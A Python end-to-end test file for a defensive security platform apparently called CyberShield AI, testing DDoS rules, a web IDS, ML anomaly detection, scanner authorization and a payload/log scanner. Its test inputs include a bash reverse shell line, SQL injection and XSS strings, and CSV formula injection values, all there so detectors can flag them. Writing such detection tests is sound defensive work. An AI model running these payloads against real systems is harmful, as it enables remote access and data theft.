"""Comprehensive end-to-end verification tests for CyberShield AI."""

import asyncio
import sys
from pathlib import Path
import httpx

ROOT = Path(__file__).resolve().parent.parent
if str(ROOT) not in sys.path:
    sys.path.insert(0, str(ROOT))

from backend.app.main import app, app_state
from backend.app.database.connection import SessionLocal, init_db
from backend.app.rules.advanced_rules import AdvancedRuleEngine, is_broadcast_or_multicast, BACKGROUND_SERVICE_PORTS
from backend.app.rules.rule_engine import RuleBasedDetectionEngine
from backend.app.detection.web_ids import WebThreatDetector
from backend.app.ml.detector import AIDetectionEngine
from backend.app.defense.firewall import (
    ActiveDefenseManager,
    build_os_firewall_commands,
    get_local_machine_ips,
)
from backend.app.scanner.network_scanner import (
    validate_target_format,
    check_target_authorization,
    seed_authorized_lab_targets,
    parse_port_spec,
)
from backend.app.intelligence.ip_analyzer import analyze_ip_with_dataset_ai


# ----------------------------------------------------------------------
# 1. UNIT TESTS: RULES, BROADCAST FILTERING, WEB IDS, ML & FIREWALL HONESTY
# ----------------------------------------------------------------------

def test_ddos_broadcast_and_netbios_suppression():
    """Ensure subnet broadcast (*.255) and NetBIOS/mDNS discovery chatter do not trigger DDoS alerts."""
    engine = AdvancedRuleEngine()
    assert is_broadcast_or_multicast("10.42.127.255") is True
    assert is_broadcast_or_multicast("224.0.0.251") is True
    assert is_broadcast_or_multicast("ff02::fb") is True
    assert 137 in BACKGROUND_SERVICE_PORTS

    for i in range(60):
        res = engine.check_ddos_distributed(
            src_ip=f"10.42.127.{10 + (i % 15)}",
            dst_ip="10.42.127.255",
            dst_port=137,
        )
        assert res is None

    # Below calibrated threshold (60 pkts from 7 sources to unicast HTTP) should NOT false-positive
    for i in range(60):
        res = engine.check_ddos_distributed(
            src_ip=f"198.51.100.{10 + (i % 7)}",
            dst_ip="192.168.1.50",
            dst_port=80,
        )
        assert res is None

    # Sustained flood exceeding both 8 unique sources and 150 packets MUST trigger deterministic rule alert
    triggered = None
    for i in range(160):
        res = engine.check_ddos_distributed(
            src_ip=f"198.51.100.{10 + (i % 10)}",
            dst_ip="192.168.1.50",
            dst_port=80,
        )
        if res:
            triggered = res
            break

    assert triggered is not None
    assert triggered["threat_category"] == "DDoS"
    assert triggered["confidence"] is None


def test_web_ids_signatures_and_benign_baseline():
    """Verify WebThreatDetector flags real SQLi/XSS indicators with measured latency and ignores benign requests."""
    detector = WebThreatDetector()

    benign = detector.evaluate_request(
        src_ip="127.0.0.1",
        endpoint="/api/overview",
        method="GET",
        query_params={"filter": "all"},
        body_text="",
        headers={},
        status_code=200,
    )
    assert benign is None

    sqli = detector.evaluate_request(
        src_ip="203.0.113.10",
        endpoint="/api/overview",
        method="GET",
        query_params={"search": "test' UNION SELECT password FROM users--"},
        body_text="",
        headers={},
        status_code=200,
    )
    assert sqli is not None
    assert sqli["threat_category"] == "SQL Injection"
    assert sqli["confidence"] is None
    assert sqli["detection_latency_ms"] >= 0.0

    xss = detector.evaluate_request(
        src_ip="203.0.113.11",
        endpoint="/api/auth/register",
        method="POST",
        query_params={},
        body_text='{"full_name": "<script>alert(1)</script>"}',
        headers={},
        status_code=200,
    )
    assert xss is not None
    assert xss["threat_category"] == "Cross-Site Scripting"


def test_ml_engine_latency_and_unknown_anomaly_honesty():
    """Verify ML inference measures real latency and marks extreme unseen outliers without synthetic confidence."""
    engine = AIDetectionEngine()
    assert engine.is_loaded is True

    outlier_flow = {
        "dst_port": 31337,
        "flow_duration": 1000,
        "total_fwd_packets": 999999,
        "total_bwd_packets": 0,
        "total_length_fwd_packets": 99999999,
        "total_length_bwd_packets": 0,
        "fwd_packet_length_max": 65000,
        "fwd_packet_length_mean": 50000,
        "bwd_packet_length_max": 0,
        "bwd_packet_length_mean": 0,
        "flow_bytes_s": 500000000.0,
        "flow_packets_s": 999999.0,
        "flow_iat_mean": 0.01,
        "flow_iat_std": 0.01,
        "flow_iat_max": 0.02,
        "fwd_iat_mean": 0.01,
        "bwd_iat_mean": 0.0,
        "fwd_psh_flags": 0,
        "syn_flag_count": 0,
        "ack_flag_count": 0,
        "rst_flag_count": 0,
        "fin_flag_count": 0,
        "down_up_ratio": 0.0,
        "average_packet_size": 50000.0,
        "fwd_header_length": 40,
        "bwd_header_length": 0,
        "packet_length_variance": 0.0,
        "init_win_bytes_forward": 0,
        "init_win_bytes_backward": 0,
        "active_mean": 0.0,
        "idle_mean": 0.0,
    }
    pred = engine.predict_flow(outlier_flow)
    assert "inference_latency_ms" in pred
    assert pred["inference_latency_ms"] >= 0.0
    if pred["is_unknown_anomaly"]:
        assert pred["prediction"] == "Unknown Anomaly"
        assert pred["confidence"] is None


def test_firewall_honest_mitigation_and_dry_run():
    """Protected loopback IP and dry-run simulations never pretend OS firewall rule creation."""
    defense = ActiveDefenseManager()

    loopback_res = defense.block_ip("127.0.0.1", reason="Unit test check", threat_category="PortScan")
    assert loopback_res["success"] is False
    assert loopback_res["mitigation_status"] == "MITIGATION_RECOMMENDED"

    dry_res = defense.block_ip("203.0.113.77", reason="Dry run simulation", threat_category="DDoS", dry_run=True)
    assert dry_res["mitigation_status"] == "SIMULATED_MITIGATION"
    assert dry_res["firewall_verified"] is False
    assert not defense.is_blocked("203.0.113.77")


def test_port_scanner_validation_and_authorization():
    """Public/unauthorized IP must be blocked by policy while loopback and approved targets are allowed."""
    init_db()
    with SessionLocal() as db:
        seed_authorized_lab_targets(db)

    ok_fmt, _ = validate_target_format("127.0.0.1")
    assert ok_fmt is True
    bad_fmt, _ = validate_target_format("not-an-ip-address")
    assert bad_fmt is False

    allowed_pub, reason_pub = check_target_authorization("192.169.229.145")
    assert allowed_pub is False
    assert "not an authorized" in reason_pub.lower()

    allowed_local, _ = check_target_authorization("127.0.0.1")
    assert allowed_local is True


# ----------------------------------------------------------------------
# 2. FASTAPI INTEGRATION TESTS (ENDPOINTS, DB PERSISTENCE & EXPORTS)
# ----------------------------------------------------------------------

def test_api_integration_e2e_workflows():
    """Verify full backend HTTP pipeline across Overview, Scanner, Simulator, Test Reports & Triage."""
    init_db()
    with SessionLocal() as db:
        seed_authorized_lab_targets(db)

    if app_state.ai_engine is None:
        app_state.ai_engine = AIDetectionEngine()
    if app_state.rule_engine is None:
        app_state.rule_engine = RuleBasedDetectionEngine()

    async def _run():
        transport = httpx.ASGITransport(app=app)
        async with httpx.AsyncClient(transport=transport, base_url="http://testserver") as client:
            # A. Health & Overview contract
            health = await client.get("/api/health")
            assert health.status_code == 200

            overview = await client.get("/api/overview")
            assert overview.status_code == 200
            ov = overview.json()
            for key in [
                "total_monitored_events",
                "false_positive_rate_percent",
                "avg_detection_latency_ms",
                "system_health",
                "recent_test_reports",
                "incident_timeline",
            ]:
                assert key in ov

            # B. Confirm LMS routes have been completely removed (404)
            lms_removed = await client.get("/api/lms/courses")
            assert lms_removed.status_code == 404

            # C. Port scanner policy & real local scan + detail report + lab targets CRUD
            bad_scan = await client.post("/api/network-scan/port-scan", json={"target_ip": "192.169.229.145"})
            assert bad_scan.status_code in (400, 403)
            assert "not an authorized" in bad_scan.json().get("detail", "").lower()

            good_scan = await client.post("/api/network-scan/port-scan", json={"target_ip": "127.0.0.1", "ports": [8000, 9999]})
            assert good_scan.status_code == 200
            gs = good_scan.json()
            assert gs["scan_id"] is not None
            assert "duration_seconds" in gs
            detail = await client.get(f"/api/network-scan/history/{gs['scan_id']}")
            assert detail.status_code == 200
            djson = detail.json()
            assert len(djson["all_results"]) >= 2
            assert "conventional_service" in djson["all_results"][0]
            assert "observed_at" in djson["all_results"][0]

            pub_target = await client.post("/api/network-scan/targets", json={"target": "8.8.8.8", "label": "Invalid Public DNS"})
            assert pub_target.status_code == 400

            # D. Controlled Attack Simulator: verify all 9 scenarios -> DB Test Reports + Exports
            scen_res = await client.get("/api/simulator/scenarios")
            assert scen_res.status_code == 200
            scen_ids = {s["id"] for s in scen_res.json()["scenarios"]}
            expected_ids = {
                "BRUTE_FORCE_LOGIN",
                "DDOS_ANOMALY",
                "PORT_SCAN",
                "SQL_INJECTION",
                "XSS_INJECTION",
                "SUSPICIOUS_AUTH",
                "ABNORMAL_TRAFFIC",
                "UNKNOWN_ANOMALY",
                "BENIGN_TRAFFIC",
            }
            assert expected_ids.issubset(scen_ids)

            run_test_ids = []
            for sid in expected_ids:
                sim_res = await client.post(
                    "/api/simulator/launch-attack",
                    json={"scenario_id": sid, "target_ip": "127.0.0.1", "auto_mitigate": True},
                )
                assert sim_res.status_code == 200, f"Scenario {sid} failed: {sim_res.text}"
                body = sim_res.json()
                assert body["test_id"]
                assert body["status"] == "COMPLETED"
                assert body["final_result"] == "PASS", (
                    f"Scenario {sid} verdict={body['final_result']} actual={body['actual_detection']} "
                    f"ai={body.get('pipeline_telemetry', {}).get('ai_inference')}"
                )
                assert len(body["timeline"]) >= 4
                if sid == "BENIGN_TRAFFIC":
                    assert body["actual_detection"] == "NOT_DETECTED"
                else:
                    assert body["actual_detection"] == "DETECTED"
                    def_state = body["pipeline_telemetry"]["autonomous_active_defense"]["final_state"]
                    assert def_state in ("SIMULATED_MITIGATION", "UNDER_INVESTIGATION", "SIMULATED_NONE")
                run_test_ids.append(body["test_id"])

            # E. Persistent Test Reports & CSV / HTML Exports
            reports_res = await client.get("/api/test-reports")
            assert reports_res.status_code == 200
            rep_items = {item["test_id"] for item in reports_res.json()["items"]}
            for tid in run_test_ids:
                assert tid in rep_items

            single_rep = await client.get(f"/api/test-reports/{run_test_ids[0]}")
            assert single_rep.status_code == 200
            assert "timeline" in single_rep.json()

            csv_res = await client.get("/api/test-reports/export/csv")
            assert csv_res.status_code == 200
            assert "Test ID" in csv_res.text

            html_res = await client.get(f"/api/test-reports/export/html?test_id={run_test_ids[0]}")
            assert html_res.status_code == 200
            assert run_test_ids[0] in html_res.text

            alerts_csv = await client.get("/api/threats/alerts/export/csv")
            assert alerts_csv.status_code == 200

            # F. Security Events & Triage workflow
            sec_ev = await client.get("/api/security-events")
            assert sec_ev.status_code == 200

            alerts_res = await client.get("/api/threats/alerts")
            assert alerts_res.status_code == 200
            alerts = alerts_res.json()["items"]
            if alerts:
                aid = alerts[0]["id"]
                patch_res = await client.patch(f"/api/threats/alerts/{aid}", json={"status": "UNDER_INVESTIGATION"})
                assert patch_res.status_code == 200
                assert patch_res.json()["new_status"] == "UNDER_INVESTIGATION"

            # G. Custom Port Range Scan, Post-Scan Dataset Reload & Dataset-AI IP Safety Analysis
            custom_scan = await client.post(
                "/api/network-scan/port-scan",
                json={"target_ip": "127.0.0.1", "port_spec": "7999-8002"}
            )
            assert custom_scan.status_code == 200
            cs = custom_scan.json()
            assert cs["total_scanned"] == 4
            assert "ip_safety" in cs
            assert 0 <= cs["ip_safety"]["safety_score"] <= 100
            assert "open_door_to_attack" in cs["ip_safety"]
            assert "risk_of_getting_attacked" in cs["ip_safety"]
            assert len(cs["ip_safety"]["what_is_happening"]) >= 1
            assert "dataset_reload" in cs
            assert cs["dataset_reload"]["status"] == "RELOADED"
            assert cs["dataset_reload"]["total_combined_records"] >= 1

            ip_ai_res = await client.get("/api/intel/ip-analysis/127.0.0.1")
            assert ip_ai_res.status_code == 200
            ia = ip_ai_res.json()
            assert ia["safety_grade"] in ("SAFE", "MODERATE RISK", "HIGH RISK", "CRITICAL EXPOSURE")
            assert len(ia["dataset_ai_correlation"]["dataset_class_comparisons"]) >= 3

            ds_reload = await client.post("/api/dataset/reload")
            assert ds_reload.status_code == 200
            assert ds_reload.json()["status"] == "RELOADED"

            # H. Condition A & B AI Resolution Reports + Cross-Platform Port Hardening + Desktop Notifications
            assert custom_scan.json().get("ip_verdict") in ("SAFE", "IN DANGER")
            assert custom_scan.json().get("resolution_report", {}).get("report_id")
            assert custom_scan.json().get("desktop_notification", {}).get("title")

            harden_res = await client.post(
                "/api/defense/resolve-port-exposure",
                json={
                    "target_ip": "127.0.0.1",
                    "open_ports": [
                        {"port": 3389, "protocol": "TCP", "state": "OPEN", "conventional_service": "RDP"},
                        {"port": 8000, "protocol": "TCP", "state": "OPEN", "conventional_service": "HTTP-Alt"},
                    ],
                    "apply_os_rules": False,
                },
            )
            assert harden_res.status_code == 200
            hj = harden_res.json()
            assert hj["ip_verdict"] == "IN DANGER"
            assert hj["os_commands"]["windows"]
            assert hj["os_commands"]["macos"]
            assert hj["os_commands"]["linux"]
            rep_id = hj["resolution_report"]["report_id"]

            res_reports = await client.get("/api/resolution-reports")
            assert res_reports.status_code == 200
            rep_ids = {r["report_id"] for r in res_reports.json()["items"]}
            assert rep_id in rep_ids

            res_csv = await client.get("/api/resolution-reports/export/csv")
            assert res_csv.status_code == 200
            assert "Report ID" in res_csv.text

            res_html = await client.get(f"/api/resolution-reports/export/html?report_id={rep_id}")
            assert res_html.status_code == 200
            assert rep_id in res_html.text

            notif_test = await client.post(
                "/api/notifications/test-desktop",
                json={"target_ip": "127.0.0.1", "open_ports_count": 2, "safety_score": 55},
            )
            assert notif_test.status_code == 200
            assert "IN DANGER" in notif_test.json()["notification"]["title"]

            notif_recent = await client.get("/api/notifications/recent")
            assert notif_recent.status_code == 200
            assert len(notif_recent.json()["items"]) >= 1

            if alerts:
                solve_one = await client.post(f"/api/defense/resolve/{alerts[0]['id']}")
                assert solve_one.status_code == 200
                assert solve_one.json()["success"] is True

            solve_all = await client.post("/api/defense/resolve-all")
            assert solve_all.status_code == 200
            assert solve_all.json()["success"] is True

    asyncio.run(_run())


def test_custom_port_spec_authorization_and_ip_safety_scoring():
    """Verify custom port range parsing, confirmed other-IP authorization, and IP safety penalty mechanics."""
    assert parse_port_spec(port_spec="22,80,8000-8002") == [22, 80, 8000, 8001, 8002]
    assert len(parse_port_spec(port_spec="extended")) >= 30

    # Multicast / broadcast must NEVER be scannable even with confirm_authorized=True
    m_ok, _ = check_target_authorization("224.0.0.251", confirm_authorized=True)
    assert m_ok is False
    b_ok, _ = check_target_authorization("10.42.127.255", confirm_authorized=True)
    assert b_ok is False

    # External unicast IP requires explicit confirmation
    pub_no, _ = check_target_authorization("192.169.229.145", confirm_authorized=False)
    assert pub_no is False
    pub_yes, auth_msg = check_target_authorization("192.169.229.145", confirm_authorized=True)
    assert pub_yes is True
    assert "confirmed" in auth_msg.lower()

    # Exposed high-risk ports (SMB 445 + RDP 3389 + Telnet 23) must lower IP safety score accurately
    clean_rep = analyze_ip_with_dataset_ai("198.51.100.40", open_ports_override=[])
    risky_rep = analyze_ip_with_dataset_ai(
        "198.51.100.40",
        open_ports_override=[
            {"port": 23, "protocol": "TCP", "state": "OPEN", "conventional_service": "Telnet"},
            {"port": 445, "protocol": "TCP", "state": "OPEN", "conventional_service": "SMB"},
            {"port": 3389, "protocol": "TCP", "state": "OPEN", "conventional_service": "RDP"},
        ],
    )
    assert risky_rep["safety_score"] < clean_rep["safety_score"]
    assert risky_rep["risk_score"] > clean_rep["risk_score"]
    assert len(risky_rep["port_risks"]) == 3
    assert "445" in risky_rep["open_door_to_attack"]
    assert "PortScan" in str(risky_rep["port_risks"]) or "BruteForce" in str(risky_rep["port_risks"])


def test_benign_https_flow_no_unknown_anomaly_and_cross_platform_defense():
    """Verify live HTTPS port-443 flows do not flood Unknown Anomaly and Windows/macOS/Linux AI hardening works."""
    engine = AIDetectionEngine()
    assert engine.is_loaded is True

    https_flow = {
        "src_port": 54321,
        "dst_port": 443,
        "destination_port": 443,
        "flow_duration": 125000.0,
        "total_fwd_packets": 12,
        "total_bwd_packets": 14,
        "total_fwd_len": 1800,
        "total_bwd_len": 12500,
        "fwd_pkt_len_max": 517,
        "fwd_pkt_len_min": 0,
        "fwd_pkt_len_mean": 150.0,
        "fwd_pkt_len_std": 180.0,
        "bwd_pkt_len_max": 1440,
        "bwd_pkt_len_min": 0,
        "bwd_pkt_len_mean": 890.0,
        "bwd_pkt_len_std": 450.0,
        "flow_bytes_per_sec": 114400.0,
        "flow_pkts_per_sec": 208.0,
        "flow_iat_mean": 5000.0,
        "flow_iat_std": 8000.0,
        "flow_iat_max": 45000.0,
        "flow_iat_min": 100.0,
        "fwd_iat_total": 120000.0,
        "fwd_iat_mean": 10900.0,
        "bwd_iat_total": 118000.0,
        "bwd_iat_mean": 9000.0,
        "fwd_header_len": 384,
        "bwd_header_len": 448,
        "fwd_pkts_per_sec": 96.0,
        "bwd_pkts_per_sec": 112.0,
        "pkt_len_min": 0,
        "pkt_len_max": 1440,
        "pkt_len_mean": 550.0,
        "pkt_len_std": 490.0,
        "fin_flag_cnt": 1,
        "syn_flag_cnt": 1,
        "rst_flag_cnt": 0,
        "psh_flag_cnt": 4,
        "ack_flag_cnt": 24,
        "urg_flag_cnt": 0,
        "down_up_ratio": 1.16,
        "avg_pkt_size": 570.0,
        "init_win_bytes_fwd": 65535,
        "init_win_bytes_bwd": 65535,
    }
    pred = engine.predict_flow(https_flow)
    assert pred["is_malicious"] is False
    assert pred["is_unknown_anomaly"] is False

    # Cross-platform CLI command builder
    ip_cmds = build_os_firewall_commands(ip="203.0.113.55")
    assert "netsh advfirewall" in ip_cmds["windows"]
    assert "pfctl" in ip_cmds["macos"]
    assert "ufw deny" in ip_cmds["linux"]

    port_cmds = build_os_firewall_commands(port=3389)
    assert "localport=3389" in port_cmds["windows"]
    assert "port 3389" in port_cmds["macos"]
    assert "3389/tcp" in port_cmds["linux"]

    local_ips = get_local_machine_ips()
    assert "127.0.0.1" in local_ips
    assert "::1" in local_ips

    defense = ActiveDefenseManager()
    assert defense.apply_port_hardening_os_rule(8000)["skipped"] is True


def test_universal_website_scanner_ip_ports_history_and_forecast():
    """Verify ANY website URL/domain can be scanned for DNS IPs, ports, threats, attack history & upcoming forecast."""
    init_db()
    if app_state.ai_engine is None:
        app_state.ai_engine = AIDetectionEngine()

    async def _run():
        transport = httpx.ASGITransport(app=app)
        async with httpx.AsyncClient(transport=transport, base_url="http://testserver") as client:
            # 1. Arbitrary public website scan (domain without scheme)
            pub_res = await client.post(
                "/api/website-scan/analyze",
                json={
                    "target_url": "example.com",
                    "ports": [80, 443],
                    "check_exposures": False,
                    "test_waf": False,
                },
            )
            assert pub_res.status_code == 200, pub_res.text
            pj = pub_res.json()
            assert pj["hostname"] == "example.com"
            assert pj["scan_uid"].startswith("WEB-")
            assert "dns_info" in pj and "all_ips" in pj["dns_info"]
            assert pj["ports_scan"]["total_scanned"] == 2
            assert "attack_history" in pj and "total_attacks_happened" in pj["attack_history"]
            assert "upcoming_attacks" in pj and len(pj["upcoming_attacks"]["forecasts"]) == 5
            assert pj["verdict"] in ("SAFE", "MODERATE RISK", "IN DANGER")
            assert "desktop_notification" in pj

            # 2. Localhost explicit port website scan
            loc_res = await client.post(
                "/api/website-scan/analyze",
                json={
                    "target_url": "http://127.0.0.1:8000",
                    "ports": [8000, 9999],
                },
            )
            assert loc_res.status_code == 200
            lj = loc_res.json()
            assert lj["dns_info"]["primary_ip"] == "127.0.0.1"
            assert lj["attack_history"]["previous_scans_count"] >= 0

            # 3. History & saved detail persistence
            hist = await client.get("/api/website-scan/history")
            assert hist.status_code == 200
            uids = {item["scan_uid"] for item in hist.json()["items"]}
            assert pj["scan_uid"] in uids
            assert lj["scan_uid"] in uids

            detail = await client.get(f"/api/website-scan/history/{pj['scan_uid']}")
            assert detail.status_code == 200
            assert detail.json()["hostname"] == "example.com"

            # 4. Website AI hardening endpoint
            hard = await client.post(
                "/api/website-scan/harden",
                json={
                    "target_ip_or_host": "example.com",
                    "open_ports": [{"port": 80, "state": "OPEN", "conventional_service": "HTTP"}],
                    "apply_os_rules": False,
                },
            )
            assert hard.status_code == 200
            assert hard.json()["resolution_report"]["report_id"]

            # 5. Live Telemetry AI Assistant Chatbot
            chat_brief = await client.get("/api/chat/live-brief")
            assert chat_brief.status_code == 200
            cb = chat_brief.json()
            assert cb["intent"] == "LIVE_ACTIVITY_BRIEF"
            assert "snapshot" in cb

            for q, expected_intent in [
                ("Explain latest threats", "THREATS_EXPLAIN"),
                ("Why is my IP safe or in danger?", "PORT_IP_SAFETY"),
                ("Explain my latest website scan", "WEBSITE_INTEL"),
                ("How does real-time vs dataset work?", "ARCHITECTURE_HOW_IT_WORKS"),
                ("What threats can CyberShield detect?", "HELP_AND_CAPABILITIES"),
            ]:
                cr = await client.post("/api/chat/ask", json={"question": q, "current_tab": "overview"})
                assert cr.status_code == 200
                cj = cr.json()
                assert cj["intent"] == expected_intent
                assert len(cj["reply"]) > 20

    asyncio.run(_run())


def test_extended_security_toolkit_4_engines():
    """Verify Host Connections/Process scan, Payload/FIM scanner, Auth/HTTP Log analyzer & ARP/DNS audit."""
    from backend.app.scanner.security_toolkit import detect_arp_mac_conflicts

    init_db()

    # Unit test: ARP duplicate unicast MAC conflict detection (ignoring broadcast MAC)
    conflicts = detect_arp_mac_conflicts([
        {"ip": "192.168.1.1", "mac": "aa:bb:cc:dd:ee:01"},
        {"ip": "192.168.1.99", "mac": "aa-bb-cc-dd-ee-01"},
        {"ip": "192.168.1.255", "mac": "ff:ff:ff:ff:ff:ff"},
        {"ip": "224.0.0.251", "mac": "01:00:5e:00:00:fb"},
    ])
    assert len(conflicts) == 1
    assert conflicts[0]["mac"] == "aa:bb:cc:dd:ee:01"
    assert set(conflicts[0]["conflicting_ips"]) == {"192.168.1.1", "192.168.1.99"}

    async def _run():
        transport = httpx.ASGITransport(app=app)
        async with httpx.AsyncClient(transport=transport, base_url="http://testserver") as client:
            # 1. Live Host Connections & Processes
            c_res = await client.post("/api/tools/connections/scan")
            assert c_res.status_code == 200
            cj = c_res.json()
            assert cj["verdict"] in ("SAFE", "SUSPICIOUS", "IN DANGER")
            assert "listeners" in cj and "established_connections" in cj

            # 2. Payload & File Secret/Malware Scanner
            clean_p = await client.post(
                "/api/tools/payload-scan",
                json={"content": "print('hello cybershield')", "filename": "ok.py"},
            )
            assert clean_p.status_code == 200
            assert clean_p.json()["verdict"] == "CLEAN"

            bad_p = await client.post(
                "/api/tools/payload-scan",
                json={
                    "content": 'AWS_ACCESS_KEY_ID="AKIAIOSFODNN7EXAMPLE"\npowershell -EncodedCommand AAA\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1',
                    "filename": "evil.ps1",
                },
            )
            assert bad_p.status_code == 200
            bp = bad_p.json()
            assert "DANGER" in bp["verdict"]
            f_ids = {f["id"] for f in bp["findings"]}
            assert "AWS_ACCESS_KEY" in f_ids
            assert "POWERSHELL_ENCODED" in f_ids
            assert "REVERSE_SHELL_BASH" in f_ids

            # 3. Critical File Integrity Monitor (FIM)
            fim_init = await client.post("/api/tools/fim-check", json={"rebaseline": True})
            assert fim_init.status_code == 200
            fim_chk = await client.post("/api/tools/fim-check", json={"rebaseline": False})
            assert fim_chk.status_code == 200
            assert fim_chk.json()["verdict"] == "SAFE"
            assert fim_chk.json()["modified_count"] == 0
            assert fim_chk.json()["missing_count"] == 0

            # 4. Auth & Access Log Intrusion Analyzer
            sample_logs = "\n".join([
                "Failed password for root from 203.0.113.55 port 4001 ssh2",
                "Failed password for admin from 203.0.113.55 port 4002 ssh2",
                "Failed password for deploy from 203.0.113.55 port 4003 ssh2",
                "Failed password for ubuntu from 203.0.113.55 port 4004 ssh2",
                "sudo: guest : user NOT in sudoers from 198.51.100.80",
                "GET /search?q=1' UNION SELECT password FROM users-- UA=\"sqlmap/1.7\" 198.51.100.77",
            ])
            log_res = await client.post("/api/tools/log-analyze", json={"log_text": sample_logs})
            assert log_res.status_code == 200
            lj = log_res.json()
            assert lj["findings_count"] >= 4
            cats = lj["category_breakdown"]
            assert "SSH Brute-Force" in cats
            assert "Password Spraying" in cats
            assert "Privilege Escalation Attempt" in cats
            assert "SQL Injection Probe" in cats

            # 5. ARP Spoof & DNS Integrity Audit
            arp_res = await client.post("/api/tools/arp-dns-audit")
            assert arp_res.status_code == 200
            aj = arp_res.json()
            assert aj["verdict"] in ("SAFE", "SUSPICIOUS")
            assert len(aj["adapters"]) >= 1
            assert len(aj["dns_checks"]) >= 3

            # 6. Toolkit Persistent History
            hist_res = await client.get("/api/tools/history")
            assert hist_res.status_code == 200
            tools_seen = {item["tool_name"] for item in hist_res.json()["items"]}
            assert {"HOST_CONNECTIONS", "PAYLOAD_SCAN", "FIM_CHECK", "LOG_ANALYZER", "ARP_DNS_AUDIT"}.issubset(tools_seen)

    asyncio.run(_run())


def test_web_auth_shield_and_password_policy():
    """Verify Tool 5 (Web Auth & Credential Defense Shield) passively audits login defenses & evaluates password policy safely."""
    import asyncio
    from unittest.mock import patch, MagicMock
    from httpx import AsyncClient, ASGITransport
    from backend.app.main import app

    async def _run():
        transport = ASGITransport(app=app)
        async with AsyncClient(transport=transport, base_url="http://testserver") as client:
            # 1. Invalid scheme rejected cleanly (HTTP 400)
            bad = await client.post("/api/tools/auth-shield/website", json={"target_url": "ftp://invalid.local"})
            assert bad.status_code == 400

            # 2. Weak cleartext login site flagged AT RISK with Nginx/Fail2Ban defense blueprints
            weak_resp = MagicMock()
            weak_resp.status_code = 200
            weak_resp.url = "http://weak-login.example/login"
            weak_resp.headers = {"Server": "nginx/1.18.0", "Set-Cookie": "sid=abc123; Path=/"}
            weak_resp.raw = MagicMock()
            weak_resp.raw.headers.getlist.return_value = ["sid=abc123; Path=/"]
            weak_resp.text = '<html><body><form action="http://weak-login.example/auth" method="post"><input type="password" name="pw"></form></body></html>'

            with patch("requests.get", return_value=weak_resp):
                r_weak = await client.post("/api/tools/auth-shield/website", json={"target_url": "http://weak-login.example/login"})
                assert r_weak.status_code == 200
                wj = r_weak.json()
                assert wj["verdict"] == "AT RISK"
                assert wj["checks"]["https_transport"] is False
                assert wj["checks"]["cookies_hardened"] is False
                assert wj["checks"]["password_form_detected"] is True
                assert "limit_req_zone" in wj["hardening_blueprints"]["nginx_rate_limit"]
                assert "[http-auth-shield]" in wj["hardening_blueprints"]["fail2ban_jail"]

            # 3. Password Policy Check: weak password flagged AT RISK & never echoed back
            weak_secret = "password123"
            r_pw_weak = await client.post("/api/tools/auth-shield/password-policy", json={"candidate": weak_secret})
            assert r_pw_weak.status_code == 200
            assert weak_secret not in r_pw_weak.text
            assert r_pw_weak.json()["verdict"] == "AT RISK"

            # 4. Password Policy Check: strong password scores PROTECTED & never echoed back
            strong_secret = "K9$mP#vQ2!xL8@zR4wT"
            r_pw_strong = await client.post("/api/tools/auth-shield/password-policy", json={"candidate": strong_secret})
            assert r_pw_strong.status_code == 200
            assert strong_secret not in r_pw_strong.text
            assert r_pw_strong.json()["verdict"] == "PROTECTED"

    asyncio.run(_run())


def test_system_ip_detection_and_present_past_future_status():
    """Verify host system IP auto-detection plus Present/Past/Future status across Port & Website scanners."""
    import asyncio
    from httpx import AsyncClient, ASGITransport
    from backend.app.main import app
    from backend.app.database.connection import SessionLocal
    from backend.app.database.models import ThreatAlert

    # Seed a historical alert targeting port 8000 so past port attack correlation has guaranteed telemetry
    with SessionLocal() as db:
        db.add(ThreatAlert(
            title="[E2E Test] Historical SQLi Probe on Port 8000",
            description="Automated test historical port 8000 incident",
            src_ip="198.51.100.44",
            dst_ip="127.0.0.1",
            dst_port=8000,
            protocol="TCP",
            detection_type="RULE_BASED",
            threat_category="SQL Injection",
            severity="HIGH",
            status="RESOLVED",
            mitigation_status="MITIGATION_VERIFIED",
        ))
        db.commit()

    async def _run():
        transport = ASGITransport(app=app)
        async with AsyncClient(transport=transport, base_url="http://testserver") as client:
            # 1. Host System IP Detection
            sys_res = await client.get("/api/scanner/system-ip")
            assert sys_res.status_code == 200
            sj = sys_res.json()
            assert sj["primary_ip"]
            assert sj["hostname"]
            assert len(sj["adapters"]) >= 1
            assert "present_status" in sj and sj["present_status"]["verdict"] in ("SAFE", "MODERATE RISK", "IN DANGER")

            # 2. Port Scan with Present / Past / Future status
            ps_res = await client.post(
                "/api/network-scan/port-scan",
                json={"target_ip": "127.0.0.1", "port_spec": "80,8000", "max_threads": 4},
            )
            assert ps_res.status_code == 200
            pj = ps_res.json()
            assert pj["present_status"]["safety_score"] >= 0
            assert pj["past_attacks"]["total_past_attacks_on_ports"] >= 1
            assert pj["past_attacks"]["per_port_past_attacks"]["8000"]["total_attacks"] >= 1
            assert "forecasts" in pj["future_forecast"] and len(pj["future_forecast"]["forecasts"]) >= 3
            assert "future_answer_summary" in pj["future_forecast"]

            # 3. Website Scan Present / Past / Future per-port correlation
            ws_res = await client.post(
                "/api/website-scan/analyze",
                json={"target_url": "http://127.0.0.1:8000", "port_spec": "80,8000"},
            )
            assert ws_res.status_code == 200
            wj = ws_res.json()
            assert "present_status" in wj and "website_verdict" in wj["present_status"]
            assert "per_port_past_attacks" in wj["attack_history"]
            assert wj["attack_history"]["per_port_past_attacks"]["8000"]["total_attacks"] >= 1
            assert "future_answer_summary" in wj["upcoming_attacks"]

            # 4. Chatbot knows detected system IP + past/future port exposure
            chat_res = await client.post(
                "/api/chat/ask",
                json={"question": "What is my system IP and can my ports get attacked in future?"},
            )
            assert chat_res.status_code == 200
            assert chat_res.json()["intent"] == "PORT_IP_SAFETY"
            assert "Detected System IP" in chat_res.json()["reply"]

    asyncio.run(_run())


def test_security_hardening_ssrf_xss_csv_cors_and_settings():
    """Verify SSRF metadata protection, HTML XSS escaping, CSV formula neutralization, strict CORS, and settings bounds."""
    import asyncio
    from httpx import AsyncClient, ASGITransport
    from backend.app.main import app
    from backend.app.database.connection import SessionLocal
    from backend.app.database.models import ThreatAlert

    xss_title = "<script>alert('xss_test')</script>=CMD|calc"
    inserted_id = None
    with SessionLocal() as db:
        row = ThreatAlert(
            title=xss_title,
            description="Synthetic XSS & CSV formula safety verification alert",
            src_ip="198.51.100.99",
            dst_ip="127.0.0.1",
            dst_port=80,
            protocol="TCP",
            detection_type="RULE_BASED",
            threat_category="=IMPORTXML",
            severity="HIGH",
            status="RESOLVED",
            mitigation_status="MITIGATION_VERIFIED",
        )
        db.add(row)
        db.commit()
